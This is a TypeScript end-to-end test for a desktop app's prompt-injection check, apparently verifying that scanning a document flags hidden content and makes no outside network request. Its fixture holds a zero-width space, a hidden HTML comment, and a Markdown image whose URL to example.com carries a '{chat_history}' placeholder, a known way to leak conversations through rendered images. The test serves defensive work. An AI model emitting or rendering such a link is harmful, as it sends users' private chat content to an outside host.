import { writeFileSync } from 'node:fs';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { MainWindowPage } from '../../pages/MainWindowPage';
import { PromptInjectionPanelPage } from '../../pages/PromptInjectionPanelPage';
import { DesktopApp } from '../../support/DesktopApp';
import { TestWorkspace } from '../../support/TestWorkspace';

const APP_HOSTS = new Set(['tauri.localhost', 'ipc.localhost', 'mdx-image.localhost']);
const HIDDEN_CONTENT_DOCUMENT = 'hidden-content.md';

/** Hidden characters are written as escapes, so this file never holds them itself. */
function hiddenContentDocument(): string {
  return [
    '# Hidden content',
    '',
    'A word with a zero\u200Bwidth space inside.',
    '',
    '<!-- a comment that a reader of the page never sees -->',
    '',
    '![status](https://example.com/pixel.png?q={chat_history})',
    '',
  ].join('\n');
}

describe('the prompt injection check', () => {
  let workspace: TestWorkspace;
  let app: DesktopApp;
  let mainWindow: MainWindowPage;
  let panel: PromptInjectionPanelPage;

  beforeEach(async () => {
    workspace = TestWorkspace.create();
    writeFileSync(workspace.documentPath(HIDDEN_CONTENT_DOCUMENT), hiddenContentDocument());
    app = await DesktopApp.launch({ workspace, documentFileNames: [HIDDEN_CONTENT_DOCUMENT] });
    mainWindow = new MainWindowPage(app.browser);
    panel = new PromptInjectionPanelPage(app.browser);
    await mainWindow.waitForDocumentHeading('Hidden content');
  });

  afterEach(async () => {
    await app.quit();
    workspace.remove();
  });

  it('makes no network request while it checks a document with remote addresses', async () => {
    await panel.runCheckFromCommandPalette();
    await panel.waitForSummary('highest High');

    const loadedUrls = await app.browser.execute(() =>
      performance.getEntriesByType('resource').map((entry) => entry.name),
    );

    expect(loadedUrls.filter((url) => !APP_HOSTS.has(new URL(url).hostname))).toEqual([]);
  });
});
